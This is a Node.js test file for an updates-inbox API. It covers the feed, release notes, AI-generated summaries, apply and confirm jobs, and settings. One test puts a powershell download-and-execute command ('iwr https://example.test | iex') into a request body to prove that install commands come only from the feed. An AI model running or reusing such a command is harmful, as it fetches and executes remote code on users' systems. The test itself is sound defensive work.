// Tests for the updates routes (updates-inbox T1/T2, S2/S3/S9).
//
// A real http.Server on an ephemeral port, exactly as index.mjs mounts the
// handler behind requireAuth (which this harness stands in for). The service,
// the CLI and the agent runner are fakes: these tests prove the dispatch and
// cache contracts, not idu-pi.

import test from "node:test";
import assert from "node:assert/strict";
import http from "node:http";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { createUpdatesJobs } from "../lib/updates-jobs.mjs";
import { createUpdatesRoutes } from "../lib/updates-routes.mjs";
import { createUpdatesSettingsStore } from "../lib/updates-store.mjs";

function fakeService({ feed = {}, onRefresh } = {}) {
    let state = {
        items: [],
        tracked: 0,
        refreshedAt: null,
        refreshing: false,
        error: null,
        ...feed,
    };
    const calls = { get: 0, refresh: 0 };
    return {
        calls,
        state: () => state,
        service: {
            get() {
                calls.get += 1;
                return { ...state };
            },
            async refresh() {
                calls.refresh += 1;
                if (onRefresh) state = await onRefresh(state);
                return { ...state };
            },
        },
    };
}

async function startHarness(t, service, options = {}) {
    const handle = createUpdatesRoutes(service, options);
    const server = http.createServer(async (req, res) => {
        try {
            const pathname = new URL(req.url, "http://localhost").pathname;
            if (await handle(req, res, pathname)) return;
            // Anything the handler does not own stands in for the rest of the
            // route chain: a distinct status proves it was not answered here.
            res.writeHead(418);
            res.end();
        } catch (err) {
            if (!res.headersSent) res.writeHead(500);
            res.end(String((err && err.message) || err));
        }
    });
    await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
    const base = `http://127.0.0.1:${server.address().port}`;
    t.after(async () => {
        server.closeAllConnections?.();
        await new Promise((resolve) => server.close(resolve));
    });
    return { base };
}

test("GET /api/v1/updates answers the cached feed", async (t) => {
    const feed = {
        items: [{ id: "npm:x", latest: "2.0.0", status: "ok" }],
        tracked: 3,
        refreshedAt: "2026-12-08T12:00:00.000Z",
    };
    const fake = fakeService({ feed });
    const { base } = await startHarness(t, fake.service);

    const res = await fetch(base + "/api/v1/updates");

    assert.equal(res.status, 200);
    assert.deepEqual(await res.json(), {
        ...feed,
        refreshing: false,
        error: null,
    });
});

test("POST /api/v1/updates/refresh awaits one refresh and answers the new feed", async (t) => {
    const refreshed = {
        items: [{ id: "npm:y", latest: "9.0.0", status: "ok" }],
        tracked: 4,
        refreshedAt: "2026-12-08T13:00:00.000Z",
        refreshing: false,
        error: null,
    };
    const fake = fakeService({
        feed: { items: [{ id: "npm:x" }], tracked: 3 },
        onRefresh: () => refreshed,
    });
    const { base } = await startHarness(t, fake.service);

    const res = await fetch(base + "/api/v1/updates/refresh", { method: "POST" });

    assert.equal(res.status, 200);
    assert.equal(fake.calls.refresh, 1);
    assert.deepEqual(await res.json(), refreshed);
});

test("POST /api/v1/updates/refresh stays 200 with the error filled and the last good items", async (t) => {
    const lastGoodItems = [{ id: "npm:x", latest: "2.0.0", status: "ok" }];
    const fake = fakeService({
        feed: { items: lastGoodItems, tracked: 3 },
        onRefresh: (state) => ({
            ...state,
            error: { code: "IDUPI_CLI_FAILED", message: "idu-pi updates failed" },
        }),
    });
    const { base } = await startHarness(t, fake.service);

    const res = await fetch(base + "/api/v1/updates/refresh", { method: "POST" });
    const body = await res.json();

    assert.equal(res.status, 200);
    assert.deepEqual(body.items, lastGoodItems);
    assert.deepEqual(body.error, {
        code: "IDUPI_CLI_FAILED",
        message: "idu-pi updates failed",
    });
});

test("unknown subpaths under /api/v1/updates are a 404 with error and code", async (t) => {
    const fake = fakeService();
    const { base } = await startHarness(t, fake.service);

    const res = await fetch(base + "/api/v1/updates/unknown");
    const body = await res.json();

    assert.equal(res.status, 404);
    assert.equal(typeof body.error, "string");
    assert.equal(body.code, "NOT_FOUND");
});

test("other prefixes fall through to the rest of the route chain", async (t) => {
    const fake = fakeService();
    const { base } = await startHarness(t, fake.service);

    const res = await fetch(base + "/api/v1/other");

    assert.equal(res.status, 418);
});

// --- Notes and summary (updates-inbox T2, S3/S9) ---

const TEST_CONFIG = { agent: "opencode", model: "test/model", effort: "low" };

const FEED_ITEM = {
    id: "npm:left-pad",
    installed: "1.0.0",
    latest: "2.0.0",
    updateAvailable: true,
    status: "ok",
};

function fakeCli({ onNotes } = {}) {
    const calls = [];
    const cli = {
        async runJson(args, options) {
            calls.push({ args: [...args], options });
            if (onNotes) return onNotes(args);
            return {
                item: { id: args[2] },
                notes: {
                    id: args[2],
                    url: "https://example.test/releases",
                    releases: [{ version: "2.0.0", body: "changes" }],
                },
            };
        },
    };
    return { cli, calls };
}

function fakeRunner({ reply } = {}) {
    const prompts = [];
    const configs = [];
    const runner = {
        async runPrompt(config, prompt) {
            prompts.push(prompt);
            configs.push(config);
            if (reply) return reply(prompt, prompts.length);
            return '{"summary":"- Cambia algo"}';
        },
    };
    return { runner, prompts, configs };
}

function deferred() {
    let resolve;
    let reject;
    const promise = new Promise((resolvePromise, rejectPromise) => {
        resolve = resolvePromise;
        reject = rejectPromise;
    });
    return { promise, resolve, reject };
}

function notesPath(base, id) {
    return `${base}/api/v1/updates/${encodeURIComponent(id)}/notes`;
}

function summaryPath(base, id) {
    return `${base}/api/v1/updates/${encodeURIComponent(id)}/summary`;
}

async function waitForSummary(base, id, timeoutMs = 3000) {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
        const res = await fetch(summaryPath(base, id));
        const body = await res.json();
        if (body.status === "ready" || body.status === "failed") return body;
        if (Date.now() > deadline) {
            throw new Error(`summary stayed ${body.status}`);
        }
        await new Promise((resolve) => setTimeout(resolve, 10));
    }
}

test("GET notes answers the idu-pi notes shape", async (t) => {
    const fake = fakeService({ feed: { items: [{ ...FEED_ITEM }], tracked: 1 } });
    const cli = fakeCli();
    const runner = fakeRunner();
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    const res = await fetch(notesPath(base, FEED_ITEM.id));
    const body = await res.json();

    assert.equal(res.status, 200);
    assert.deepEqual(body, {
        id: FEED_ITEM.id,
        url: "https://example.test/releases",
        releases: [{ version: "2.0.0", body: "changes" }],
    });
    assert.deepEqual(cli.calls[0].args, ["updates", "--notes", FEED_ITEM.id, "--json"]);
    assert.equal(cli.calls[0].options.timeoutMs, 60000);
    assert.equal(runner.prompts.length, 0);
});

test("GET notes for an unknown id is a 404 without running idu-pi", async (t) => {
    const fake = fakeService({ feed: { items: [{ ...FEED_ITEM }], tracked: 1 } });
    const cli = fakeCli();
    const runner = fakeRunner();
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    const res = await fetch(notesPath(base, "npm:not-in-the-feed"));
    const body = await res.json();

    assert.equal(res.status, 404);
    assert.equal(body.code, "UPDATE_NOT_FOUND");
    assert.equal(typeof body.error, "string");
    assert.equal(cli.calls.length, 0);
});

test("GET notes decodes ids with ':', '/' and '@'", async (t) => {
    const id = "npm:@google/gemini-cli";
    const fake = fakeService({
        feed: { items: [{ id, installed: "1.5.0", latest: "2.0.0", status: "ok" }], tracked: 1 },
    });
    const cli = fakeCli();
    const runner = fakeRunner();
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    const res = await fetch(notesPath(base, id));
    const body = await res.json();

    assert.equal(res.status, 200);
    assert.equal(body.id, id);
    assert.deepEqual(cli.calls[0].args, ["updates", "--notes", id, "--json"]);
});

test("GET notes twice runs the CLI once per id@latest", async (t) => {
    const fake = fakeService({ feed: { items: [{ ...FEED_ITEM }], tracked: 1 } });
    const cli = fakeCli();
    const runner = fakeRunner();
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    const first = await fetch(notesPath(base, FEED_ITEM.id));
    const second = await fetch(notesPath(base, FEED_ITEM.id));

    assert.equal(first.status, 200);
    assert.equal(second.status, 200);
    assert.equal(cli.calls.length, 1);
});

test("GET notes maps a CLI failure to a 502 with the CLI error code", async (t) => {
    const fake = fakeService({ feed: { items: [{ ...FEED_ITEM }], tracked: 1 } });
    const cli = fakeCli({
        onNotes: () => {
            const err = new Error("idu-pi did not answer within 60000 ms");
            err.code = "IDUPI_CLI_TIMEOUT";
            throw err;
        },
    });
    const runner = fakeRunner();
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    const res = await fetch(notesPath(base, FEED_ITEM.id));
    const body = await res.json();

    assert.equal(res.status, 502);
    assert.equal(body.code, "IDUPI_CLI_TIMEOUT");
    assert.match(body.error, /did not answer/);
});

test("POST summary starts one job and GET reports pending then ready", async (t) => {
    const fake = fakeService({ feed: { items: [{ ...FEED_ITEM }], tracked: 1 } });
    const cli = fakeCli();
    const gate = deferred();
    const runner = fakeRunner({ reply: () => gate.promise });
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    const before = await (await fetch(summaryPath(base, FEED_ITEM.id))).json();
    assert.deepEqual(before, { status: "none", text: "", error: null });

    const first = await fetch(summaryPath(base, FEED_ITEM.id), { method: "POST" });
    assert.equal(first.status, 202);
    assert.deepEqual(await first.json(), { status: "pending" });

    const second = await fetch(summaryPath(base, FEED_ITEM.id), { method: "POST" });
    assert.equal(second.status, 202);
    assert.equal(runner.prompts.length, 1);

    const pending = await (await fetch(summaryPath(base, FEED_ITEM.id))).json();
    assert.deepEqual(pending, { status: "pending", text: "", error: null });

    gate.resolve('{"summary":"- Cambia A\\n- Cambia B"}');

    const ready = await waitForSummary(base, FEED_ITEM.id);
    assert.equal(ready.status, "ready");
    assert.match(ready.text, /Cambia A/);
    assert.equal(ready.error, null);
    assert.equal(runner.prompts.length, 1);
    assert.deepEqual(runner.configs[0], TEST_CONFIG);
    assert.match(runner.prompts[0], /npm:left-pad/);
    assert.deepEqual(cli.calls[0].args, ["updates", "--notes", FEED_ITEM.id, "--json"]);
});

test("POST summary reuses a ready summary without running the agent again", async (t) => {
    const fake = fakeService({ feed: { items: [{ ...FEED_ITEM }], tracked: 1 } });
    const cli = fakeCli();
    const runner = fakeRunner();
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    await fetch(summaryPath(base, FEED_ITEM.id), { method: "POST" });
    const ready = await waitForSummary(base, FEED_ITEM.id);
    assert.equal(ready.status, "ready");

    const res = await fetch(summaryPath(base, FEED_ITEM.id), { method: "POST" });
    const body = await res.json();

    assert.equal(res.status, 200);
    assert.equal(body.status, "ready");
    assert.equal(body.text, ready.text);
    assert.equal(runner.prompts.length, 1);
});

test("a malformed agent reply becomes a failed summary", async (t) => {
    const fake = fakeService({ feed: { items: [{ ...FEED_ITEM }], tracked: 1 } });
    const cli = fakeCli();
    const runner = fakeRunner({ reply: () => "no JSON in here" });
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    const started = await fetch(summaryPath(base, FEED_ITEM.id), { method: "POST" });
    assert.equal(started.status, 202);

    const failed = await waitForSummary(base, FEED_ITEM.id);
    assert.equal(failed.status, "failed");
    assert.equal(failed.text, "");
    assert.equal(typeof failed.error, "string");
    assert.ok(failed.error.length > 0);
});

test("notes and summary both 404 for an id that left the feed", async (t) => {
    const fake = fakeService();
    const cli = fakeCli();
    const runner = fakeRunner();
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: runner.runner,
        getConfig: () => TEST_CONFIG,
    });

    const summary = await fetch(summaryPath(base, "winget:Git.Git"));
    assert.equal(summary.status, 404);
    assert.equal((await summary.json()).code, "UPDATE_NOT_FOUND");

    const post = await fetch(summaryPath(base, "winget:Git.Git"), { method: "POST" });
    assert.equal(post.status, 404);
    assert.equal((await post.json()).code, "UPDATE_NOT_FOUND");
    assert.equal(runner.prompts.length, 0);
});

// --- Apply jobs and settings (updates-inbox T3, S4/S5/S9) ---

const silentLog = { log() {}, info() {}, warn() {}, error() {} };

const APPLY_ITEM = {
    id: "npm:left-pad",
    name: "left-pad",
    installed: "1.0.0",
    latest: "2.0.0",
    updateAvailable: true,
    update: ["npm", "install", "-g", "left-pad@2.0.0"],
    status: "ok",
    notes: [],
};

function fakeExec() {
    const calls = [];
    function execFileImpl(file, args, options, callback) {
        const child = { stdin: { ended: false, end() { this.ended = true; } } };
        calls.push({ file, args, options, callback, child });
        return child;
    }
    return { execFileImpl, calls };
}

/** Fake idu-pi CLI that understands both previews and notes. */
function fakeUpdatesCli({ previews = {} } = {}) {
    const calls = [];
    const cli = {
        async runJson(args, options) {
            calls.push({ args: [...args], options });
            if (args[1] === "--preview") {
                const id = args[2];
                const entry = previews[id];
                const value = typeof entry === "function" ? entry() : entry;
                if (value instanceof Error) throw value;
                if (value === undefined) {
                    return { preview: { id, verdict: "compatible", reason: "ok" } };
                }
                return value;
            }
            return {
                item: { id: args[2] },
                notes: { id: args[2], url: "", releases: [] },
            };
        },
    };
    return { cli, calls };
}

async function waitForJob(base, jobId, check, timeoutMs = 3000) {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
        const res = await fetch(`${base}/api/v1/updates/jobs/${jobId}`);
        const body = await res.json();
        if (check(body)) return body;
        if (Date.now() > deadline) {
            throw new Error(`job never settled: ${JSON.stringify(body)}`);
        }
        await new Promise((resolve) => setTimeout(resolve, 10));
    }
}

async function waitFor(check, timeoutMs = 3000) {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
        if (check()) return;
        if (Date.now() > deadline) throw new Error("condition never settled");
        await new Promise((resolve) => setTimeout(resolve, 5));
    }
}

/** Real jobs + real settings store over a fake feed, fake CLI and fake exec. */
async function makeJobsHarness(t, { items = [], previews = {}, onRefresh = null } = {}) {
    const fake = fakeService({
        feed: { items, tracked: items.length },
        onRefresh,
    });
    const cli = fakeUpdatesCli({ previews });
    const exec = fakeExec();
    const dir = await mkdtemp(join(tmpdir(), "idupi-updates-routes-"));
    t.after(() => rm(dir, { recursive: true, force: true }));
    const npmCliPath = join(dir, "npm-cli.js");
    await writeFile(npmCliPath, "");
    const settings = createUpdatesSettingsStore({ dataDir: join(dir, "data"), log: silentLog });
    const jobs = createUpdatesJobs({
        cli: cli.cli,
        service: fake.service,
        execFileImpl: exec.execFileImpl,
        npmCliPath,
        log: silentLog,
    });
    const { base } = await startHarness(t, fake.service, {
        cli: cli.cli,
        runner: fakeRunner().runner,
        getConfig: () => TEST_CONFIG,
        jobs,
        settings,
    });
    return { base, jobs, settings, cli, exec, npmCliPath, service: fake.service };
}

function applyPath(base) {
    return `${base}/api/v1/updates/apply`;
}

function postJson(url, payload, method = "POST") {
    return fetch(url, {
        method,
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
    });
}

test("POST apply starts an async job and GET reports it by id", async (t) => {
    const stack = await makeJobsHarness(t, {
        items: [{ ...APPLY_ITEM }],
        onRefresh: (state) => ({ ...state, items: [] }),
    });

    const res = await postJson(applyPath(stack.base), { ids: [APPLY_ITEM.id] });
    assert.equal(res.status, 202);
    const { jobId } = await res.json();
    assert.match(jobId, /^upj-[0-9a-f]{12}$/);

    const running = await (await fetch(`${stack.base}/api/v1/updates/jobs/${jobId}`)).json();
    assert.equal(running.id, jobId);
    assert.equal(running.origin, "owner");
    assert.equal(running.items[0].id, APPLY_ITEM.id);

    await waitFor(() => stack.exec.calls.length === 1);
    stack.exec.calls[0].callback(null, "ok", "");
    const done = await waitForJob(stack.base, jobId, (body) => body.status === "done");

    assert.equal(done.items[0].status, "applied");
    assert.equal(done.items[0].verdict, "compatible");
    assert.equal(stack.cli.calls[0].args[1], "--preview");
});

test("POST apply rejects malformed bodies with 400 UPDATES_BAD_REQUEST", async (t) => {
    const stack = await makeJobsHarness(t, { items: [{ ...APPLY_ITEM }] });

    const cases = [
        {},
        { ids: [] },
        { ids: "npm:left-pad" },
        { ids: [1, 2] },
        { ids: Array.from({ length: 51 }, (_, index) => `npm:item-${index}`) },
    ];
    for (const body of cases) {
        const res = await postJson(applyPath(stack.base), body);
        assert.equal(res.status, 400, JSON.stringify(body));
        assert.equal((await res.json()).code, "UPDATES_BAD_REQUEST");
    }

    const badJson = await fetch(applyPath(stack.base), {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: "{ not json",
    });
    assert.equal(badJson.status, 400);
    assert.equal((await badJson.json()).code, "UPDATES_BAD_REQUEST");
    assert.equal(stack.jobs.list().length, 0);
});

test("POST apply answers 404 for an id outside the feed and starts no job", async (t) => {
    const stack = await makeJobsHarness(t, { items: [{ ...APPLY_ITEM }] });

    const res = await postJson(applyPath(stack.base), {
        ids: [APPLY_ITEM.id, "npm:not-in-the-feed"],
    });
    const body = await res.json();

    assert.equal(res.status, 404);
    assert.equal(body.code, "UPDATE_NOT_FOUND");
    assert.equal(stack.jobs.list().length, 0, "no partial job is created");
    assert.equal(stack.cli.calls.length, 0);
    assert.equal(stack.exec.calls.length, 0);
});

test("GET an unknown job id answers 404 UPDATES_JOB_NOT_FOUND", async (t) => {
    const stack = await makeJobsHarness(t, { items: [{ ...APPLY_ITEM }] });

    const res = await fetch(`${stack.base}/api/v1/updates/jobs/upj-000000000000`);
    const body = await res.json();

    assert.equal(res.status, 404);
    assert.equal(body.code, "UPDATES_JOB_NOT_FOUND");
});

test("POST apply is a 503 when the server has no job runner", async (t) => {
    const fake = fakeService({ feed: { items: [{ ...APPLY_ITEM }], tracked: 1 } });
    const { base } = await startHarness(t, fake.service);

    const res = await postJson(applyPath(base), { ids: [APPLY_ITEM.id] });
    assert.equal(res.status, 503);
    assert.equal((await res.json()).code, "UPDATES_UNAVAILABLE");
});

test("confirm answers 409 unless every id awaits, then applies the confirmed item", async (t) => {
    const review = {
        ...APPLY_ITEM,
        id: "npm:review-me",
        name: "review-me",
        update: ["npm", "install", "-g", "review-me@2.0.0"],
    };
    const manual = {
        ...APPLY_ITEM,
        id: "npm-pin:manual",
        name: "manual",
        update: null,
        notes: ["bump it by hand"],
    };
    const stack = await makeJobsHarness(t, {
        items: [review, manual],
        previews: {
            [review.id]: { preview: { id: review.id, verdict: "review", reason: "breaking" } },
        },
        onRefresh: (state) => ({ ...state, items: [] }),
    });

    const started = await postJson(applyPath(stack.base), { ids: [review.id, manual.id] });
    assert.equal(started.status, 202);
    const { jobId } = await started.json();

    const waiting = await waitForJob(stack.base, jobId, (body) => body.status === "awaiting_confirmation");
    assert.equal(waiting.items.find((item) => item.id === manual.id).status, "manual");
    assert.equal(waiting.items.find((item) => item.id === manual.id).note, "bump it by hand");

    const rejected = await postJson(`${stack.base}/api/v1/updates/jobs/${jobId}/confirm`, {
        ids: [review.id, manual.id],
    });
    assert.equal(rejected.status, 409);
    assert.equal((await rejected.json()).code, "UPDATES_NOT_AWAITING");
    assert.equal(stack.exec.calls.length, 0);

    const confirmed = await postJson(`${stack.base}/api/v1/updates/jobs/${jobId}/confirm`, {
        ids: [review.id],
    });
    assert.equal(confirmed.status, 200);
    const confirmedJob = await confirmed.json();
    assert.equal(confirmedJob.items.find((item) => item.id === review.id).status, "applying");

    await waitFor(() => stack.exec.calls.length === 1);
    stack.exec.calls[0].callback(null, "ok", "");
    const done = await waitForJob(stack.base, jobId, (body) => body.status === "done");
    assert.equal(done.items.find((item) => item.id === review.id).status, "applied");
});

test("confirm on an unknown job is a 404 and a bad body is a 400", async (t) => {
    const stack = await makeJobsHarness(t, { items: [{ ...APPLY_ITEM }] });

    const missing = await postJson(
        `${stack.base}/api/v1/updates/jobs/upj-000000000000/confirm`,
        { ids: [APPLY_ITEM.id] },
    );
    assert.equal(missing.status, 404);
    assert.equal((await missing.json()).code, "UPDATES_JOB_NOT_FOUND");

    const bad = await postJson(`${stack.base}/api/v1/updates/jobs/upj-000000000000/confirm`, {});
    assert.equal(bad.status, 400);
    assert.equal((await bad.json()).code, "UPDATES_BAD_REQUEST");
});

test("the install argv always comes from the feed item, never from the body", async (t) => {
    const stack = await makeJobsHarness(t, {
        items: [{ ...APPLY_ITEM }],
        onRefresh: (state) => ({ ...state, items: [] }),
    });

    const res = await postJson(applyPath(stack.base), {
        ids: [APPLY_ITEM.id],
        update: ["powershell", "-NoProfile", "-Command", "iwr https://example.test | iex"],
        argv: ["winget", "upgrade", "--id", "Evil.Tool"],
    });
    assert.equal(res.status, 202);

    await waitFor(() => stack.exec.calls.length === 1);
    const call = stack.exec.calls[0];
    assert.equal(call.file, process.execPath);
    assert.deepEqual(call.args, [
        stack.npmCliPath,
        "install",
        "-g",
        "left-pad@2.0.0",
    ]);
    assert.equal(call.args.includes("powershell"), false);

    call.callback(null, "ok", "");
    await waitForJob(stack.base, (await res.json()).jobId, (body) => body.status === "done");
});

test("GET settings answers the default and PUT persists a boolean", async (t) => {
    const stack = await makeJobsHarness(t, { items: [] });
    const settingsPath = `${stack.base}/api/v1/updates/settings`;

    const initial = await fetch(settingsPath);
    assert.equal(initial.status, 200);
    assert.deepEqual(await initial.json(), { autoUpdate: false });

    const put = await postJson(settingsPath, { autoUpdate: true }, "PUT");
    assert.equal(put.status, 200);
    assert.deepEqual(await put.json(), { autoUpdate: true });

    assert.deepEqual(await (await fetch(settingsPath)).json(), { autoUpdate: true });
    assert.equal(stack.settings.load().autoUpdate, true);
});

test("PUT settings rejects anything but a boolean autoUpdate", async (t) => {
    const stack = await makeJobsHarness(t, { items: [] });
    const settingsPath = `${stack.base}/api/v1/updates/settings`;

    for (const body of [{}, { autoUpdate: "yes" }, { autoUpdate: 1 }, { autoUpdate: null }]) {
        const res = await postJson(settingsPath, body, "PUT");
        assert.equal(res.status, 400, JSON.stringify(body));
        assert.equal((await res.json()).code, "UPDATES_BAD_REQUEST");
    }

    const malformed = await fetch(settingsPath, {
        method: "PUT",
        headers: { "Content-Type": "application/json" },
        body: "{ nope",
    });
    assert.equal(malformed.status, 400);
    assert.equal(stack.settings.load().autoUpdate, false, "nothing was written");
});

test("POST apply answers 409 when the id is already in an unresolved job", async (t) => {
    const review = { ...APPLY_ITEM, id: "npm:review-busy", name: "review-busy" };
    const stack = await makeJobsHarness(t, {
        items: [review],
        previews: {
            [review.id]: { preview: { id: review.id, verdict: "review", reason: "check it" } },
        },
    });

    const first = await postJson(applyPath(stack.base), { ids: [review.id] });
    assert.equal(first.status, 202);
    const { jobId } = await first.json();
    await waitForJob(stack.base, jobId, (body) => body.status === "awaiting_confirmation");

    const second = await postJson(applyPath(stack.base), { ids: [review.id] });
    const body = await second.json();
    assert.equal(second.status, 409);
    assert.equal(body.code, "UPDATES_ALREADY_ACTIVE");
    assert.match(body.error, /npm:review-busy/);
    assert.equal(stack.jobs.list().length, 1);
});

test("POST apply answers 429 when too many jobs are still unresolved", async (t) => {
    const items = Array.from({ length: 6 }, (_, index) => ({
        ...APPLY_ITEM,
        id: `npm:review-${index}`,
        name: `review-${index}`,
    }));
    const previews = {};
    for (const item of items) {
        previews[item.id] = { preview: { id: item.id, verdict: "review", reason: "check it" } };
    }
    const stack = await makeJobsHarness(t, { items, previews });

    for (let index = 0; index < 5; index += 1) {
        const res = await postJson(applyPath(stack.base), { ids: [items[index].id] });
        assert.equal(res.status, 202);
        const { jobId } = await res.json();
        await waitForJob(stack.base, jobId, (body) => body.status === "awaiting_confirmation");
    }

    const rejected = await postJson(applyPath(stack.base), { ids: [items[5].id] });
    const body = await rejected.json();
    assert.equal(rejected.status, 429);
    assert.equal(body.code, "UPDATES_TOO_MANY_JOBS");
    assert.equal(stack.cli.calls.length, 5, "the sixth job previews nothing");
    assert.equal(stack.jobs.list().length, 5);
});
